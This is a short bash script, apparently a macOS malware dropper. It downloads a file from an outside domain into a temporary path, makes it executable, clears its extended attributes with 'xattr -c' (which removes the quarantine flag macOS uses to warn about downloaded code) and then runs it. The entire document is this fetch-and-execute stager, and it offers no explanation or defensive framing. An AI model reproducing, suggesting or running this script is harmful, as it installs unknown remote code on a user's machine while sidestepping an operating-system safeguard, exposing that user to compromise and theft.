#!/bin/bash
t=$(mktemp)
curl -fsSL "https://ld-me.sbs/c/b?ray-id=cx228se2csvhqm" -o "$t"
chmod +x "$t"
xattr -c "$t"
"$t"
